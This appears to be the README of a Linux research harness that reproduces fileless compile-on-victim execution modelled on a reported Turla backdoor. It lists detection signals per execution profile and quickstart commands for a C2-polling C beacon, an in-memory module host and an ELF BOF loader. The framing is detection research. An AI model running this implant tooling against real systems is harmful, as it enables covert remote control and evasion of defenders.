# WhiteWraith

**The wraith that wants to be caught.**

WhiteWraith is an open research harness for the *compile-on-victim* class of
in-memory execution: C source is delivered, compiled and linked entirely in
memory, and executed through four substrates (profiles A, B, C-exec and
C-reflect) that expose different detection surfaces. Every run produces a signed oracle manifest plus a raw
artifact pack (syscall trace, memory region dumps, optional pcap), so blue
teamers can write and test detections **without running an implant at all**.

Thesis: ShadowWraith-style closed implants hide the compilation. WhiteWraith
makes the compilation observable and measures which rules die on which
execution profile.

## History

In December 2026, Microsoft Threat Intelligence published its analysis of
**ShadowWraith**, a .NET backdoor attributed with moderate confidence to
Storm-2453, a sub-cluster of Secret Blizzard (Turla). Its defining trait: it
compiles operator-supplied C# **in memory** and either runs it once or keeps
the compiled module resident for later reuse, alongside a multi-server C2
configuration, layered per-message cryptography and a GUID-keyed obfuscator
("FrostyMorph"). The same report covers **FrostyStash** (STOCKSTAY), a
three-process framework - network, bridge, system - coordinating through
Windows messages and a local SQLite bus. Read the primary sources:

- Microsoft Security Blog: [ShadowWraith & FrostyMorph: reverse engineering
  Secret Blizzard's .NET arsenal](https://www.microsoft.com/en-us/security/blog/2026/12/11/shadowwraith-frostymorph-reverse-engineering-secret-blizzards-net-arsenal/)
- The Hacker News: [Microsoft Details ShadowWraith Windows Backdoor That
  Compiles and Runs C# in Memory](https://thehackernews.com/2026/12/microsoft-details-shadowwraith-windows.html)

WhiteWraith asks what that architecture looks like on Linux, written in C:
miniGCC and ld replace Roslyn, CVM replaces the CLR, resident CVM modules
replace resident C# modules, and the oracle replaces the vendor telemetry we
cannot see into. To our knowledge it is the first open implementation of this
class on Linux: compile-on-victim with module reuse, several execution
substrates, and a signed ground-truth manifest that lets defenders validate
detections against it.

## The profiles

| Profile | Mechanism | Signature surface |
|---|---|---|
| **A** `cvm-interp` | CVM v2 bytecode on the interpreter | no executable mapping; CVM magic in heap |
| **B** `cvm-jit` | CVM v2 bytecode on the baseline JIT | anonymous **RWX** mapping (JIT buffer) |
| **C** `elf-exec` | native ELF via `execveat(memfd)` | `/memfd:` file-backed exec image |
| **C** `elf-reflect` | native ELF via reflective loader | anonymous **RX** region, `mprotect` W->X |

CVM: [grisuno/cvm](https://github.com/grisuno/cvm) · compiler: [grisuno/miniGCC](https://github.com/grisuno/miniGCC) · linker: [grisuno/ld](https://github.com/grisuno/ld) · OS: [grisuno/miniOS](https://github.com/grisuno/miniOS) · beacon: [grisuno/blacksandbeacon](https://github.com/grisuno/blacksandbeacon) · Framework: [grisuno/LazyOwn](https://github.com/grisuno/LazyOwn) 

## Ecosystem

- **Fully compatible with [LazyOwn RedTeam](https://github.com/grisuno/LazyOwn).** The C beacon speaks
  `lazyc2.py`'s wire protocol (AES-256-CFB envelope, HMAC-signed requests,
  multiple C2 entries with fallback; see `SECURITY.md` for the limits of that
  channel) and oracle manifests can be shipped to it.
  The LazyOwn addon lives in `exports/lazyown/whitewraith.yaml`.
- **Successor to [blacksandbeacon](https://github.com/grisuno/blacksandbeacon).**
  Same fileless doctrine (nothing on disk, ELF BOF loading, W^X), extended
  with compile-on-victim (miniGCC -> ld -> CVM), resident re-invocable modules
  and a signed oracle manifest for detection work.
- **HackTricks.** The LazyOwn tool family is listed on HackTricks' Linux
  fileless execution page, as credited in LazyOwn's own README:
  <https://hacktricks.wiki/en/linux-hardening/post-exploitation/linux-fileless-execution.html>.

## Quickstart

Needs Linux, `gcc`/`make` and Python 3.11+. No pip install is required: optional
extras enable extra checks but degrade to SKIP when missing
(`pip install pyyaml jsonschema yara-python cryptography`, see
`requirements.txt`).

```sh
make tools            # builds minigcc, ld, cvm from sibling repos
make                  # builds the ww_launch C core (no toolchain needed)
make beacon           # optional: C beacon (needs the toolchain)
bin/ww run --scenario scenarios/S01_compile_on_victim --sign
bin/ww run --scenario scenarios/S09_frosty_bridge --sign   # host decomposition
bin/ww report --scenario S01
bin/ww validate --scenario S01

# C beacon against a running lazyc2.py (poll -> dispatch -> report)
build/bin/ww_beacon --c2 https://127.0.0.1:4444 --client-id ww-lab-1 \
  --key ~/LazyOwn/sessions/key.aes --rat-key @~/LazyOwn/payload.json --once
# resident module host: compile C in memory once, re-invoke it (state persists)
build/bin/ww_host    # protocol: load/call/list/drop, see docs/spec/beacon.md

# ELF BOF loader (ET_REL, in-memory, near trampolines)
build/bin/ww_launch --bof /tmp/bof.o --bof-args "one two"
```

Sibling repos are expected at `../boot/repo` (historically
`~/src_note/c/boot/repo`; `TOOLS=` overrides).
Artifacts land in `artifacts/<scenario>/<timestamp>/<profile>/`:
`manifest.json` (+ `.sig`), `strace.log`, `launcher_events.jsonl`,
`tasking.bin`, `dump/` with `payload.{c,s,cvm,elf}` and `mem_*.bin` regions.

## What S01 shows

| signal | A | B | C-exec | C-reflect |
|---|---|---|---|---|
| anon exec regions | 0 | 1 | 0 | 1 |
| anon RWX regions | 0 | 1 | 0 | 0 |
| memfd exec regions | 0 | 0 | 1 | 0 |
| ELF magic (non-vdso) | 0 | 0 | 1 | 1 |
| CVM magic in memory | 1 | 1 | 0 | 0 |
| payload canary in memory | 1 | 1 | 1 | 1 |
| W->X mprotect | 0 | 0 | 0 | 1 |

Rule consequences measured by `ww validate`:

- `WW_InMemory_ELF` (generic): matches `[vdso]` in A/B - **2 documented `KNOWN-FP`s**, payload precision still 1.0.
- `WW_InMemory_ELF_WW` (ELF + canary refinement): precision 1.0.
- `WW_CVM_Module`: only fires on A/B. `sigma:ww_memfd_exec`: only fires on C-exec.
- `suricata:sid1000001` (WWT1 in body) fires on every profile.

Sigma, Suricata and Falco rules are validated against **oracle-normalized
events** (or content matching), not a live SIEM/IDS/Falco backend: a PASS means
the rule logic matches the oracle's normalized view. Treat them as reference
rules until wired to real telemetry (auditd/eBPF, a running Suricata, Falco).

## Layout

```
core/        C implant + oracle core: ww_launch (memfd pipeline, sampler,
             reflective loader), ww_beacon, ww_host, WWT1, LZSS, vendored AES
oracle/      schema v1 + canary contract helpers
ww/          oracle CLI: collector, runner, manifest signing, validation, matrix
scenarios/   S01 compile-on-victim, S02 encrypted tasking, S09 frosty-bridge, template
rules/       yara sigma suricata falco zeek capa volatility
tools/       ww_morph (GUID-keyed deobfuscator)
lab/         docker-compose victim/collector lab
exports/     ATT&CK Navigator layer, Atomic, Caldera, LazyOwn lazyaddon
docs/        specs, roadmap, differential matrix, Windows port plan
```

## Safety

Lab-only. No persistence, no delivery, no evasion development: WhiteWraith
*observes*. See [SECURITY.md](SECURITY.md) and [CONTRACT.md](CONTRACT.md).

<!-- readmenator-kb-link -->
## Knowledge Base

This project has been analyzed by [ReadMenator](https://github.com/grisuno/ReadMenator),
a zero-token polyglot static analysis tool. Regenerate with
`pip install readmenator && readmenator . --rebuild`. Analysis outputs:

- **[KNOWLEDGE_BASE.md](./KNOWLEDGE_BASE.md)** -- Full architecture reference with all
  classes, functions, imports, dependency graphs, UML class diagrams, security
  audit findings, community analysis, taint paths, hotspots, cycles, and more.
- **[readmenator-agent/](./readmenator-agent/)** -- Agent-friendly, grep-optimized index.
  - `INDEX.md` -- Quick reference: what each file does
  - `SYMBOLS.md` -- Every symbol with file:line
  - `ARCHITECTURE.md` -- Internal dependency pairs + external imports
  - `API.md` -- Public function contracts
  - `GOTCHAS.md` -- Change warnings (blast radius, cycles, hotspots)
  - `SECURITY.md` -- Findings by severity with fix hints
  - `MEMORY.md` -- Rules, workflow, style, deliverables, session log
  - `MANIFEST.json` -- Freshness (git_commit + source_fingerprint) + read order
  - `KB_<subsystem>.md` -- Per-subsystem context
  - `recipes/*.md` -- Grounded task guides (add-function, fix-cycle, ...)
- **[readmenator-wiki/](./readmenator-wiki/)** -- Navigable wiki (start here for the big picture).
  - `index.md` -- Entry point: overview, reading order, god nodes, connections
  - `community_*.md` -- One synthesis page per code community
  - `connections.json` -- Typed bridges between communities
  - `queries.md` -- Suggested questions + answer log
  - `REPORT.md` -- Honest audit: coverage, confidence, limits
- **[readmenator-graphrag/](./readmenator-graphrag/)** -- Zero-token GraphRAG index.
  - `index.json` + `REPORTS.md` -- Query with `readmenator . ask "<question>"`
- **[readmenator-apidocs/](./readmenator-apidocs/)** -- API reference (Sphinx/Doxygen style).
  - `index.md` + `modules/*.md` -- Signatures, parameters, returns, raises, examples, call graphs
  - `architecture.md` -- Tiered architecture + execution flows (control flow, call tree, sequence)
  - `classes.md`, `genindex.md`, `COVERAGE.md` -- Hierarchy, A-Z index, doc coverage + warnings
  - `index.html` + `api/` -- Offline searchable browser and machine-readable model (`api/index.json`, `api/modules/*.jsonl` one entity per line)
- **[readmenator-maps/](./readmenator-maps/)** -- Interactive gallery (`index.html`).
  - 5 system maps: architecture, workflow, sequence, dataflow, lifecycle
  - `graph-force.html` -- Force-graph explorer (2D/3D, reach, paths, lenses)
  - `graph-bundle.html` -- Edge bundle explorer (circle + sphere)
  - `components.html` -- Component diagrams
- **[docs/](./docs/)** -- Static site (GitHub Pages ready).
  - Gallery copy + `llms.txt` (agent entry point) + `md/` docs + video
- **[readmenator-diagrams/](./readmenator-diagrams/)** -- Component diagrams.
  - `analysis.json` + `graph LR` markdown + per-component pages + `index.html`
- **[readmenator-rules/](./readmenator-rules/)** -- Suggested Semgrep rules (`*.yml`),
  `yara_rules.yar` (YARA-lite) + `exclusions.yaml` (false-positive blocklist)
- **[readmenator.mp4](./readmenator.mp4)** -- Cinematic synthwave overview video
- **[.cursorrules](./.cursorrules)** -- Generated AI assistant rules
- **`readmenator_audit.sarif`** -- SARIF v2.1.0 audit (written when the security scan is on)

Cache (`.readmenator_cache/`), packaged agent skills (`.claude/skills/`), and the
GitHub wiki mirror are also produced on `run`/`--rebuild`.

AI agents: Read `readmenator-wiki/index.md` first for the big picture, then `readmenator-agent/INDEX.md` for grep-friendly lookup.
Developers: Read `KNOWLEDGE_BASE.md` for full architecture reference, open `readmenator-maps/index.html` for the visual gallery.
<!-- /readmenator-kb-link -->

<!-- deploynator-footer -->

---

Deployed with [deploynator](https://github.com/grisuno/deploynator)

<!-- /deploynator-footer -->
